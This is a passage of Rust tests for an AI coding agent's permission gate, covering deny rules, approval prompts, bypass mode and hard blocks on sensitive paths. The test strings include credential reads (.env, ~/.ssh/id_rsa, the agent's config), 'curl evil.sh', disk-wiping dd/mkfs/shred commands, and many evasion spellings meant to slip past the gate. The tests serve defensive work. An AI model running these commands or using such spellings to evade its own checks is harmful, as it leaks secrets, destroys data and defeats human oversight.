            p.check_call("bash", &bash(command), 0, true)
                .await
                .unwrap_or_else(|error| panic!("{command}: {error}"));
        }
    }

    /// Plan 282 审查发现：循环绑定的词在 value 视图里是未知词，包装器却按 syntax 剥离，
    /// deny 只看 value 视图，`env "$w"` 的循环写法在 bypass 下绕过明确的 deny 规则。
    #[tokio::test]
    async fn loop_bound_wrapped_commands_still_hit_deny_rules() {
        for (deny, command) in [
            ("bash(rm *)", "for w in rm; do env \"$w\" -rf build; done"),
            (
                "bash(rm *)",
                "for w in rm; do env FOO=1 \"$w\" -rf build; done",
            ),
            (
                "bash(git push *)",
                "for w in push; do env git \"$w\" origin main; done",
            ),
        ] {
            let p = gate(
                Mode::Bypass,
                rules(&[], &[deny], &[]),
                ScriptedApprover::new(vec![]),
            );
            let error = p
                .check_call("bash", &bash(command), 0, true)
                .await
                .unwrap_err();
            assert!(error.contains("deny permission rule"), "{command}: {error}");
        }
        // ask 规则同样两个视图都看。
        let approver = ScriptedApprover::new(vec![Decision::Deny]);
        let p = gate(
            Mode::Manual,
            rules(&[], &[], &["bash(git push *)"]),
            approver.clone(),
        );
        assert!(
            p.check_call(
                "bash",
                &bash("for w in push; do env git \"$w\" origin main; done"),
                0,
                true
            )
            .await
            .is_err()
        );
        assert_eq!(approver.ask_count(), 1);
    }

    #[tokio::test]
    async fn shell_options_around_c_keep_the_script_checked() {
        // 正文位置不认识或曾被当普通参数的都要拒绝；常见写法不能误拦。
        for (command, blocked) in [
            ("bash -e -c 'cat .env'", true),
            ("bash -c -- 'cat .env'", true),
            ("bash -O extglob -c 'cat notes.txt'", true),
            ("zsh -c -oshwordsplit 'cat .env' unused", true),
            ("bash -euo pipefail -c 'cat notes.txt'", false),
            // 登录、交互 shell 让回放的 HOME 不可信（env -a 把 argv[0] 改成 `-bash` 同样是
            // 登录 shell，plan 272）。plan 284 起未知目标只是未决读取，正文已分析就不硬拒。
            ("bash -euo pipefail -c 'cat \"$HOME/public.txt\"'", false),
            ("bash -l -c 'cat \"$HOME/public.txt\"'", false),
            ("env bash -c 'cat \"$HOME/public.txt\"'", false),
            ("env -a -bash bash -c 'cat \"$HOME/public.txt\"'", false),
            (
                "env --argv0=-bash bash -c 'cat \"$HOME/public.txt\"'",
                false,
            ),
            (
                "env --argv0 -bash bash -c 'cat \"$HOME/public.txt\"'",
                false,
            ),
            ("bash -l -c 'cat \"$HOME/.ssh/id_rsa\"'", true),
        ] {
            let p = gate(
                Mode::Bypass,
                rules(&[], &[], &[]),
                ScriptedApprover::new(vec![]),
            );
            let result = p.check_call("bash", &bash(command), 0, true).await;
            if blocked {
                let error = result.unwrap_err();
                assert!(
                    error.contains("reading this sensitive path"),
                    "{command}: {error}"
                );
            } else {
                result.unwrap_or_else(|error| panic!("{command}: {error}"));
            }
        }
    }

    /// 循环变量被改写或取值不定时目标仍未知。plan 284 起，命令名已定位的未知目标
    /// 不再硬拒；同一条命令写出凭据文件名、或命令名本身未知时照旧硬拒。
    #[tokio::test]
    async fn mutable_or_dynamic_for_loops_still_have_unknown_targets() {
        for command in [
            "for t in first --manifest-path=.env; do cargo test \"$t\"; done",
            "for t in first .env; do cargo test --manifest-path=\"$t\"; done",
            "for _ in first second; do : .env; cat \"$_\"; done",
            "for t in first second; do t=.env; cat \"$t\"; done",
            "for t in first second; do printf -v t .env; cat \"$t\"; done",
            "for t in first second; do printf \"$format\" t .env; cat \"$t\"; done",
            "for t in first second; do eval 't=.env'; cat \"$t\"; done",
            "for t in first second; do \"$mutator\"; cat \"$t\"; done",
            "for t in first second; do : \"${t:=.env}\"; cat \"$t\"; done",
            "for t in first second; do for t in .env; do :; done; cat \"$t\"; done",
        ] {
            let p = gate(
                Mode::Bypass,
                rules(&[], &[], &[]),
                ScriptedApprover::new(vec![]),
            );
            let error = p
                .check_call("bash", &bash(command), 0, true)
                .await
                .unwrap_err();
            assert!(
                error.contains("reading this sensitive path"),
                "{command}: {error}"
            );
        }
        for command in [
            "cargo test -- \"$t\"",
            "for t in $TESTS; do cargo test -- \"$t\"; done",
            "for t in first second; do cat $t; done",
            "for RANDOM in 1 2; do cat \"$RANDOM\"; done",
            "for SECONDS in 1 2; do cat \"$SECONDS\"; done",
            "for status in 1 2; do false; cat \"$status\"; done",
            "for pipestatus in 1 2; do false; cat \"$pipestatus\"; done",
            "for t in *.txt; do cat \"$t\"; done",
            "for t in first second; do read t; cat \"$t\"; done",
            "for t in first second; do vared t; cat \"$t\"; done",
            "for t in first second; do zstyle -s :target name t; cat \"$t\"; done",
            "for t in first second; do stat -A t notes.txt; cat \"$t\"; done",
            "for t in first second; do source setup.sh; cat \"$t\"; done",
            "select t in first second; do cat \"$t\"; done",
        ] {
            let p = gate(
                Mode::Bypass,
                rules(&[], &[], &[]),
                ScriptedApprover::new(vec![]),
            );
            let verdict = p.check_call("bash", &bash(command), 0, true).await;
            assert_eq!(verdict, allowed_in(Mode::Bypass, true), "{command}");
        }
    }

    // ── layer 9: read-only self-verdict ────────────────────────────────

    #[tokio::test]
    async fn read_only_calls_skip_the_approver() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(ok(&p, "read_file", json!({"path": "x"})).await);
        assert!(ok(&p, "grep", json!({"pattern": "fn main"})).await);
        assert!(ok(&p, "glob", json!({"pattern": "**/*.rs"})).await);
        assert!(ok(&p, "bash_output", json!({"bash_id": "bg-1"})).await);
        assert!(ok(&p, "stop_bash", json!({"bash_id": "bg-1"})).await);
        assert!(ok(&p, "run_agent", json!({"prompt": "go"})).await);
        assert!(ok(&p, "tool_search", json!({"query": "select:x"})).await);
        assert!(ok(&p, "skill", json!({"name": "fixture"})).await);
        assert!(ok(&p, "list_mcp_resources", json!({})).await);
        assert!(ok(&p, "todo_write", json!({"todos": []})).await);
        assert!(ok(&p, "bash", bash("git status && ls | wc -l")).await);
        assert!(ok(&p, "bash", bash("sed -n 1,20p f.rs")).await);
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn mcp_resource_reads_follow_external_tool_approval_policy() {
        let read = json!({"server": "fixture", "uri": "fixture://note"});
        let directory = json!({"server": "fixture", "uri": "fixture://root"});

        let approver =
            ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once), Decision::Deny]);
        let manual = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(ok(&manual, "read_mcp_resource", read.clone()).await);
        assert!(!ok(&manual, "read_mcp_resource_dir", directory.clone()).await);
        assert_eq!(approver.ask_count(), 2);

        let approver = ScriptedApprover::new(vec![
            Decision::Allow(ApprovalScope::Once),
            Decision::Allow(ApprovalScope::Once),
        ]);
        let no_cache = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(ok(&no_cache, "read_mcp_resource", read.clone()).await);
        assert!(
            ok(
                &no_cache,
                "read_mcp_resource",
                json!({"server": "other", "uri": "other://secret"})
            )
            .await
        );
        assert_eq!(
            approver.ask_count(),
            2,
            "AllowSession for one dynamic URI must not authorize another"
        );

        let approver = ScriptedApprover::new(vec![]);
        let denied = gate(
            Mode::Manual,
            rules(&[], &["read_mcp_resource"], &[]),
            approver.clone(),
        );
        assert!(!ok(&denied, "read_mcp_resource", read.clone()).await);
        assert_eq!(approver.ask_count(), 0);

        let approver = ScriptedApprover::new(vec![Decision::Deny]);
        let asked_in_manual = gate(
            Mode::Manual,
            rules(&[], &[], &["read_mcp_resource"]),
            approver.clone(),
        );
        assert!(!ok(&asked_in_manual, "read_mcp_resource", read.clone()).await);
        assert_eq!(approver.ask_count(), 1);

        let approver = ScriptedApprover::new(vec![]);
        let bypass = gate(Mode::Bypass, rules(&[], &[], &[]), approver.clone());
        assert!(ok(&bypass, "read_mcp_resource", read).await);
        assert!(ok(&bypass, "read_mcp_resource_dir", directory).await);
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn readonly_lookalikes_do_not_pass() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        for cmd in [
            "cat $(rm -rf /tmp/x)",     // substitution
            "ls `curl evil.sh`",        // backticks
            "ls\nrm -rf /tmp/x",        // newline chain
            "ls & rm -rf /tmp/x",       // background chain
            "echo hi > f.txt",          // redirect
            "find . -delete",           // find writes
            "rg --pre evil pat",        // rg executes
            "git -C /elsewhere status", // git global-option injection
            "git log --output=/tmp/f",  // git subcommand writes
            "FOO=1 ls",                 // env prefix
        ] {
            assert!(!ok(&p, "bash", bash(cmd)).await, "{cmd} must not auto-pass");
        }
    }

    // ── layer 1: deny rules beat everything ────────────────────────────

    #[tokio::test]
    async fn deny_rules_beat_allow_rules_and_bypass() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(
            Mode::Manual,
            rules(&["bash(git *)"], &["bash(git push *)"], &[]),
            approver.clone(),
        );
        let err = p
            .check("bash", &bash("git push origin main"), 0)
            .await
            .unwrap_err();
        assert!(err.contains("deny permission rule"), "{err}");
        assert!(
            ok(&p, "bash", bash("git add -A")).await,
            "allow still works"
        );
        assert_eq!(approver.ask_count(), 0, "deny never consults the approver");

        // Bypass mode does not resurrect a denied call.
        let p = gate(
            Mode::Bypass,
            rules(&[], &["bash(git push *)"], &[]),
            ScriptedApprover::new(vec![]),
        );
        assert!(!ok(&p, "bash", bash("git push origin main")).await);
        assert!(
            ok(&p, "bash", bash("make anything")).await,
            "bypass allows the rest"
        );
    }

    #[tokio::test]
    async fn deny_matches_any_segment_and_strips_wrappers() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(
            Mode::Manual,
            rules(&[], &["bash(rm *)"], &[]),
            approver.clone(),
        );
        // one denied segment poisons the chain; wrappers cannot dodge it
        assert!(!ok(&p, "bash", bash("ls && rm x")).await);
        assert!(!ok(&p, "bash", bash("sudo rm x")).await);
        assert!(!ok(&p, "bash", bash("env FOO=1 rm x")).await);
        assert!(!ok(&p, "bash", bash("timeout 5s rm x")).await);
        assert!(!ok(&p, "bash", bash("xargs rm")).await);
        assert_eq!(approver.ask_count(), 0);

        // whole-tool and path-glob deny forms
        let p = gate(
            Mode::Manual,
            rules(
                &["write_file"],
                &["write_file(secrets/**)", "run_agent"],
                &[],
            ),
            ScriptedApprover::new(vec![]),
        );
        assert!(!ok(&p, "write_file", file("secrets/key.pem")).await);
        assert!(ok(&p, "write_file", file("src/main.rs")).await);
        assert!(!ok(&p, "run_agent", json!({"prompt": "x"})).await);
    }

    // ── layer 5: manual 的风险审批 ────────────────────────────────────

    #[tokio::test]
    async fn destructive_commands_ask_in_manual_even_over_allowlist() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
        let p = gate(
            Mode::Manual,
            rules(&["bash(rm *)"], &[], &[]),
            approver.clone(),
        );
        assert!(ok(&p, "bash", bash("rm -rf build")).await);
        let asked = approver.asked();
        assert_eq!(asked.len(), 1, "manual 下 allow 规则不能跳过危险操作审批");
        assert!(asked[0].description.contains("[destructive]"));
        assert_eq!(asked[0].approval_scopes, vec![ApprovalScope::Once]);
        assert_eq!(asked[0].remember_rules, None);

        // second time: deny (script exhausted) → the call is refused
        assert!(!ok(&p, "bash", bash("rm -rf build")).await);
    }

    #[tokio::test]
    async fn irreversible_commands_require_approval_in_manual() {
        for command in [
            "dd if=/dev/zero of=/dev/sda",
            "mkfs.ext4 /dev/sdb1",
            "shred secret.txt",
            "sudo dd of=/dev/sda",
        ] {
            let approver = ScriptedApprover::new(vec![Decision::Deny]);
            let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
            assert!(!ok(&p, "bash", bash(command)).await, "{command}");
            assert_eq!(approver.ask_count(), 1, "{command}");
            assert!(
                approver.asked()[0].description.contains("[destructive]"),
                "{command}"
            );
        }

        // Reading without a destination, and the two git commands kloop itself
        // reaches for: bypass runs them as before.
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Bypass, rules(&[], &[], &[]), approver.clone());
        for command in ["dd if=/dev/urandom", "git clean -fdx", "git reset --hard"] {
            assert!(ok(&p, "bash", bash(command)).await, "{command}");
        }
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn opaque_bash_is_not_auto_run_in_manual() {
        let approver = ScriptedApprover::new(vec![Decision::Deny]);
        let p = gate(
            Mode::Manual,
            rules(&[], &["bash(rm *)"], &[]),
            approver.clone(),
        );
        // 动态目标仍 opaque；局部命令证据足以命中 deny，不必等完整授权分析。
        assert!(!ok(&p, "bash", bash("rm -rf build > \"$LOG\"")).await);
        assert_eq!(approver.ask_count(), 0, "opaque 不得隐藏已知的 deny 前缀");
        // 固定输出与纯流重定向也命中同一规则。
        assert!(!ok(&p, "bash", bash("rm -rf build > cleanup.log")).await);
        assert!(!ok(&p, "bash", bash("rm -rf build > /dev/null")).await);
        assert_eq!(
            approver.ask_count(),
            0,
            "a parsed `rm` is denied by the rule, without a question"
        );
        // A parseable, non-destructive command still auto-runs with no prompt.
        assert!(ok(&p, "bash", bash("ls -la")).await);
        assert_eq!(
            approver.ask_count(),
            0,
            "manual 下已知只读的 Bash 仍直接放行"
        );
    }

    #[tokio::test]
    async fn vcs_writes_ask_each_time_and_secret_writes_are_hard_blocked() {
        let approver = ScriptedApprover::new(vec![
            Decision::Allow(ApprovalScope::Once),
            Decision::Allow(ApprovalScope::Once),
        ]);
        let p = gate(
            Mode::Manual,
            rules(&["write_file"], &[], &[]),
            approver.clone(),
        );
        for path in [".git/hooks/pre-commit", "../proj/.git/config"] {
            assert!(ok(&p, "write_file", file(path)).await, "{path}");
        }
        let asked = approver.asked();
        assert_eq!(
            asked.len(),
            2,
            "AllowSession must not stick for sensitive paths"
        );
        assert!(
            asked
                .iter()
                .all(|r| r.description.contains("[sensitive path]"))
        );
        assert!(asked.iter().all(|r| r.remember_rules.is_none()));

        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once); 4]);
        let p = gate(
            Mode::Manual,
            rules(&["write_file"], &[], &[]),
            approver.clone(),
        );
        for path in [
            "/home/u/.bashrc",
            ".env.local",
            "sub/.kloop/config.toml",
            "/x/.ssh/id_rsa",
        ] {
            let error = p
                .check_call("write_file", &file(path), 0, false)
                .await
                .expect_err(path);
            assert!(
                error.contains("writing this sensitive path"),
                "{path}: {error}"
            );
        }
        assert_eq!(
            approver.ask_count(),
            0,
            "凭据和 agent state 写入不能审批解除"
        );
    }

    /// The spill exemption is the model reading back its own oversized output.
    /// It must not become a way into the store: the credential, the transcripts,
    /// a non-spill file under `offload/`, a `..` spelling, and a second `.kloop`
    /// mention riding along in the same command all stay blocked.
    #[tokio::test]
    async fn spilled_output_is_readable_but_the_exemption_does_not_widen() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once); 16]);
        let p = gate(Mode::Bypass, rules(&[], &[], &[]), approver.clone());
        let store = "/home/u/.kloop/projects/v1/p1_abc";

        for command in [
            format!("wc -c {store}/offload/off-aL23456789Z.txt"),
            format!("python3 -c 'print(1)' < {store}/offload/off-aL23456789Z.txt"),
            format!("tail -45 {store}/offload/bg-aL23456789Z.out"),
        ] {
            assert!(
                ok(&p, "bash", json!({"command": command})).await,
                "spilled output must be readable: {command}"
            );
        }
        assert!(
            ok(
                &p,
                "read_file",
                json!({"path": format!("{store}/offload/off-aL23456789Z.txt")})
            )
            .await
        );
        assert!(!p.read_path_blocked(Path::new(&format!("{store}/offload/bg-aL23456789Z.out"))));

        for command in [
            // The credential and the transcripts are what the deny is for.
            "cat /home/u/.kloop/config.toml".to_string(),
            format!("cat {store}/sessions/20260101-000000.jsonl"),
            // Not a spill file, merely sitting next to one.
            format!("cat {store}/offload/notes.txt"),
            format!("cat {store}/offload/off-aL23456789Z.txt.bak"),
            format!("cat {store}/offload/bg-al23456789Z.out"),
            format!("cat {store}/offload/bg-aL234567890.out"),
            // Traversal forfeits the exemption, as it does for worktrees.
            format!("cat {store}/offload/../../../config.toml"),
            format!("cat {store}/offload/off-aL23456789Z.txt/../../config.toml"),
            // Masking one token must not unmask another in the same command.
            format!("cat {store}/offload/off-aL23456789Z.txt /home/u/.kloop/config.toml"),
            format!("cat {store}/offload/off-aL23456789Z.txt; cat ~/.kloop/config.toml"),
        ] {
            assert!(
                !ok(&p, "bash", json!({"command": command})).await,
                "must stay blocked: {command}"
            );
        }
        assert!(
            !ok(
                &p,
                "read_file",
                json!({"path": format!("{store}/offload/notes.txt")})
            )
            .await
        );
    }

    #[tokio::test]
    async fn sensitive_reads_are_hard_blocked_before_sandbox_and_bypass() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once); 8]);
        let p = gate(Mode::Bypass, rules(&[], &[], &[]), approver.clone());
        assert!(!ok(&p, "read_file", json!({"path": ".kloop/config.toml"})).await);
        for command in [
            "cat ~/.kloop/config.toml",
            "base64 /work/proj/.kloop/config.toml",
            "head -n 2 sub/.kloop/config.toml",
            "rg token ~/.kloop",
            "python3 -c 'print(open(\"/work/proj/.kloop/config.toml\").read())'",
        ] {
            assert!(
                p.check_call("bash", &bash(command), 0, /*sandbox_auto_allow*/ true)
                    .await
                    .is_err(),
                "sensitive command escaped: {command}"
            );
        }
        assert_eq!(
            approver.ask_count(),
            0,
            "sensitive reads are not approvable"
        );
    }

    #[tokio::test]
    async fn plan325_ampersand_file_redirects_keep_the_hard_write_boundary() {
        for command in [
            "echo x >&~/.zshrc",
            "printf x >&.env",
            "echo x >&\"$TARGET\"",
            "echo x >&=cmd",
        ] {
            for mode in [Mode::Manual, Mode::Bypass] {
                let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
                let p = gate(
                    mode,
                    rules(&["bash", "bash_write(**)"], &[], &[]),
                    approver.clone(),
                );
                for sandbox_auto_allow in [false, true] {
                    let error = p
                        .check_call("bash", &bash(command), 0, sandbox_auto_allow)
                        .await
                        .expect_err(command);
                    assert!(
                        error.contains("writing this sensitive path"),
                        "{command}: {error}"
                    );
                }
                assert_eq!(approver.ask_count(), 0, "{command}");
            }
        }
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert_eq!(
            p.check_call("bash", &bash("echo x >&2"), 0, false).await,
            allowed_in(Mode::Manual, false)
        );
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn plan325_unknown_command_option_values_are_checked_for_sensitive_paths() {
        for mode in [Mode::Manual, Mode::Bypass] {
            let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
            let p = gate(mode, rules(&[], &[], &[]), approver.clone());
            for command in [
                "node --env-file=.env -p process.env",
                "node --env-file=.ssh/config -p process.env",
                "cat .env=local",
                "cat -- -dir/.env=local",
                "=sh -c 'cat .env'",
                "noglob =sh -c 'cat .env'",
                "noglob =touch .env",
                "file --separator -- --files-from=.env",
                "cat < =dir/.git/config",
            ] {
                let error = p
                    .check_call("bash", &bash(command), 0, /*sandbox_auto_allow*/ true)
                    .await
                    .expect_err(command);
                assert!(
                    error.contains("reading this sensitive path"),
                    "{command}: {error}"
                );
            }
            assert_eq!(approver.ask_count(), 0);
        }
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert_eq!(
            p.check_call("bash", &bash("node -p process.env"), 0, true)
                .await,
            allowed_in(Mode::Manual, true)
        );
        assert_eq!(approver.ask_count(), 0);
        // 转义后的 `\=result` 是普通文件名，不是 zsh 展开；`\=sh` 也不是 shell。
        let p = gate(Mode::Bypass, rules(&[], &[], &[]), approver.clone());
        assert_eq!(
            p.check_call("bash", &bash(r"echo x > \=result"), 0, true)
                .await,
            allowed_in(Mode::Bypass, true)
        );
        assert_eq!(
            p.check_call("bash", &bash(r"\=sh -c 'cat .env'"), 0, true)
                .await,
            allowed_in(Mode::Bypass, true)
        );
        // `=grep` 展开后仍做递归搜索根检查：临时目录里有 `.env` 时硬拦。
        let dir = std::env::temp_dir()
            .join(crate::resource_id::fresh("kloop-plan325-equals-").expect("fresh id"));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join(".env"), "secret").unwrap();
        let command = format!("=grep -r password {}", dir.display());
        let error = p
            .check_call("bash", &bash(&command), 0, true)
            .await
            .expect_err(&command);
        assert!(
            error.contains("reading this sensitive path"),
            "{command}: {error}"
        );
        let _ = std::fs::remove_dir_all(&dir);
        // `uniq in -f "$n" out` 的输出路径仍进入写目标，deny 规则看得到。
        let p = gate(
            Mode::Bypass,
            rules(&[], &["bash_write(**/out.txt)"], &[]),
            approver.clone(),
        );
        let error = p
            .check_call("bash", &bash("uniq in.txt -f \"$n\" out.txt"), 0, true)
            .await
            .expect_err("uniq output target");
        assert!(error.contains("deny permission rule"), "{error}");
        // 未知短选项在 POSIXLY_CORRECT 下是输出文件，deny 规则仍能看到。
        let p = gate(
            Mode::Bypass,
            rules(&[], &["bash_write(**)"], &[]),
            approver.clone(),
        );
        let error = p
            .check_call("bash", &bash("uniq in.txt -report"), 0, true)
            .await
            .expect_err("uniq posix output target");
        assert!(error.contains("deny permission rule"), "{error}");
        // 普通文件名含 `=` 不是选项，按整词检查，不因 `.env` 后缀误拦。
        let p = gate(Mode::Bypass, rules(&[], &[], &[]), approver.clone());
        assert_eq!(
            p.check_call("bash", &bash("cat cache=.env"), 0, true).await,
            allowed_in(Mode::Bypass, true)
        );
        // 字面命令名 `=helper` 仍命中按原名的 deny 规则。
        let p = gate(
            Mode::Bypass,
            rules(&[], &["bash(=helper *)"], &[]),
            approver.clone(),
        );
        let error = p
            .check_call("bash", &bash("=helper arg"), 0, true)
            .await
            .expect_err("literal equals command deny");
        assert!(error.contains("deny permission rule"), "{error}");
        // 普通参数里的 `=report` 不应被改写成 `report`：Bash 下的 deny 不误拦。
        let p = gate(
            Mode::Bypass,
            rules(&[], &["bash(cat report)"], &[]),
            approver.clone(),
        );
        assert_eq!(
            p.check_call_with_execution(
                "bash",
                &bash("cat =report"),
                0,
                crate::sandbox::ExecutionContext::approval_only(true)
                    .with_shell_flavor(Some(crate::shell_programs::ShellFlavor::PosixSh)),
                None,
            )
            .await,
            allowed_in(Mode::Bypass, true)
        );
        // zsh 展开后的实际落点未知，任何 bash_write deny 都要看到它。
        let p = gate(
            Mode::Bypass,
            rules(&[], &["bash_write(**/report)"], &[]),
            approver.clone(),
        );
        let error = p
            .check_call("bash", &bash("touch =report"), 0, true)
            .await
            .expect_err("unknown equals write target");
        assert!(error.contains("deny permission rule"), "{error}");
        // 单横线选项不拆 `=`，`-X=.env` 不按 `.env` 读取误拦。
        let p = gate(Mode::Bypass, rules(&[], &[], &[]), approver.clone());
        assert_eq!(
            p.check_call("bash", &bash("cat -X=.env"), 0, true).await,
            allowed_in(Mode::Bypass, true)
        );
    }

    #[tokio::test]
    async fn plan325_equals_paths_follow_shell_flavor_and_argument_position() {
        use crate::sandbox::ExecutionContext;
        use crate::shell_programs::ShellFlavor;

        let p = gate(
            Mode::Bypass,
            rules(&[], &[], &[]),
            ScriptedApprover::new(vec![]),
        );
        let posix =
            ExecutionContext::approval_only(false).with_shell_flavor(Some(ShellFlavor::PosixSh));
        let zsh = ExecutionContext::approval_only(false).with_shell_flavor(Some(ShellFlavor::Zsh));
        for (command, execution, expected) in [
            ("cat =report", posix, None),
            ("cat =report", zsh, Some("reading this sensitive path")),
            ("cat ==report", posix, None),
            ("cat ==report", zsh, Some("reading this sensitive path")),
            ("cat '==report'", zsh, None),
            ("cat < =report", posix, None),
            ("cat < =report", zsh, Some("reading this sensitive path")),
            ("cat '=report'", zsh, None),
            ("echo =report", zsh, None),
            ("uniq in.txt =report", posix, None),
            (
                "uniq in.txt =report",
                zsh,
                Some("writing this sensitive path"),
            ),
            (
                "uniq in.txt =dir/.env",
                posix,
                Some("writing this sensitive path"),
            ),
            ("echo x > =report", posix, None),
            ("echo x > =report", zsh, Some("writing this sensitive path")),
            (
                "echo x > ==report",
                zsh,
                Some("writing this sensitive path"),
            ),
            ("xargs -I '{}' grep -e '{}' =report", posix, None),
            (
                "xargs -I '{}' grep -e '{}' =report",
                zsh,
                Some("reading this sensitive path"),
            ),
            (
                "xargs -I '{}' cat =report '{}'",
                posix,
                Some("reading this sensitive path"),
            ),
            (
                "zsh -c 'cat =report'",
                posix,
                Some("reading this sensitive path"),
            ),
            ("find . -name =report -fprint '=report'", zsh, None),
        ] {
            let result = p
                .check_call_with_execution("bash", &bash(command), 0, execution, None)
                .await;
            if let Some(expected) = expected {
                let error = result.expect_err(command);
                assert!(error.contains(expected), "{command}: {error}");
            } else {
                assert_eq!(result, allowed_in(Mode::Bypass, false), "{command}");
            }
        }
        let p = gate(
            Mode::Bypass,
            rules(&[], &["bash_write(**/other.txt)"], &[]),
            ScriptedApprover::new(vec![]),
        );
        let command = "find . -name =report -fprint '=report'";
        assert_eq!(
            p.check_call_with_execution("bash", &bash(command), 0, zsh, None)
                .await,
            allowed_in(Mode::Bypass, false),
        );
    }

    #[tokio::test]
    async fn plan325_relative_recursive_search_after_cd_asks_instead_of_auto_allowing() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        p.check_call("bash", &bash("cd ~ && grep -r password ."), 0, false)
            .await
            .unwrap();
        assert_eq!(approver.ask_count(), 1);
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        p.check_call(
            "bash",
            &bash("cd sub && grep -r needle /abs/path"),
            0,
            false,
        )
        .await
        .unwrap();
        assert_eq!(approver.ask_count(), 0);
        // 同一脚本里另一段命中 allow 规则，也不能把相对递归搜索段当成只读跳过。
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
        let p = gate(
            Mode::Manual,
            rules(&["bash(make *)"], &[], &[]),
            approver.clone(),
        );
        p.check_call(
            "bash",
            &bash("make && cd sub && grep -r needle ."),
            0,
            false,
        )
        .await
        .unwrap();
        assert_eq!(approver.ask_count(), 1);
    }

    #[tokio::test]
    async fn repository_size_and_find_prune_call_passes_sensitive_read_gate() {
        let command = r#"cd refs/sample && echo "== top dirs"; du -sh packages/* apps/* 2>/dev/null | sort -h | tail -40; echo "== total"; du -sh .; echo "== ts loc"; find . -path ./.git -prune -o -type f \( -name '*.ts' -o -name '*.tsx' \) -print | wc -l"#;
        for mode in [Mode::Manual, Mode::Bypass] {
            for sandbox_auto_allow in [false, true] {
                let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
                let p = gate(mode, rules(&[], &[], &[]), approver.clone());
                assert_eq!(
                    p.check_call("bash", &bash(command), 0, sandbox_auto_allow)
                        .await,
                    allowed_in(mode, sandbox_auto_allow)
                );
                assert_eq!(
                    approver.ask_count(),
                    usize::from(mode == Mode::Manual && !sandbox_auto_allow)
                );
            }
        }
    }

    #[tokio::test]
    async fn find_match_patterns_are_not_sensitive_reads() {
        let approver = ScriptedApprover::new(vec![]);
        for mode in [Mode::Manual, Mode::Plan, Mode::Bypass] {
            let p = gate(mode, rules(&[], &[], &[]), approver.clone());
            for command in [
                "find . -path './.git' -prune -o -type f -print",
                "/usr/bin/find . src -ipath '*/.git/*' -prune -or -print",
                r"find . \( -path ./.git -o -name '.env*' \) -prune -o -print",
                "find . '(' -path './.git/*' -or -iname '.git' ')' -prune -o -print",
                r"find -P . \! \( -path '*/.git/*' -o -name .git \) -type f -print0",
                "find . -maxdepth 3 -type f -not -path './.git/*' -print",
                "find -E -f src tests -iregex '.*/.git/.*' -prune -o -print",
                "find . -name .git -prune -o -path ./.git -prune -o -print",
                "find . -wholename './.git/*' -a -iwholename './.git/*' -print",
                "find . -lname './.git/config' -o -ilname './.git/config' -print",
                "find . -path ./.git -prune -o -depth -print",
                "find -d . -path ./.git -prune -o -print",
                "find . -path ./.git -print",
                "find . -path ./.git -prune -a -print",
                "find . -path ./.git -prune -o -path ./.git/config -print",
            ] {
                for sandbox_auto_allow in [false, true] {
                    assert_eq!(
                        p.check_call("bash", &bash(command), 0, sandbox_auto_allow)
                            .await,
                        allowed_in(mode, sandbox_auto_allow),
                        "{mode:?}: {command}"
                    );
                }
            }
        }
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn find_match_patterns_never_exempt_sensitive_reads() {
        let approver = ScriptedApprover::new(vec![]);
        for mode in [Mode::Manual, Mode::Bypass] {
            let p = gate(mode, rules(&[], &[], &[]), approver.clone());
            for command in [
                "cat ./.git/config",
                "find . -path ./.git -prune -o -print; cat ./.git/config",
                "find . -path ./.git -prune -o -exec cat '{}' ';'",
                "find . -path ./.git -prune -o -execdir cat '{}' ';'",
                "find . -path ./.git -prune -o -ok cat '{}' ';'",
                "find . -path ./.git -prune -o -okdir cat '{}' ';'",
                "find . -path ./.git -prune -o -delete",
                "find . -newer -path ./.git -prune -o -print",
                "find . -path ./.git -unknown -print",
                "find . -path ./.git -prune -o",
                "find . -path ./.git -prune -o -name",
                "find . '(' -path ./.git -print",
                "find . -path ./.git ')' -print",
                "find . -path ./.git -o -o -print",
                "cat -path ./.git -prune -o",
                "find . -path ./.git -prune -o -print; cat ~/.kloop/config.toml",
                "find . -path ~/.kloop/config.toml -prune -o -print",
            ] {
                for sandbox_auto_allow in [false, true] {
                    assert_eq!(
                        p.check_call("bash", &bash(command), 0, sandbox_auto_allow)
                            .await,
                        Err("bash: reading this sensitive path is blocked. Do not retry or work around the protection.".to_string()),
                        "{mode:?}: {command}"
                    );
                }
            }
        }
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn match_pattern_arguments_are_not_sensitive_reads_across_commands() {
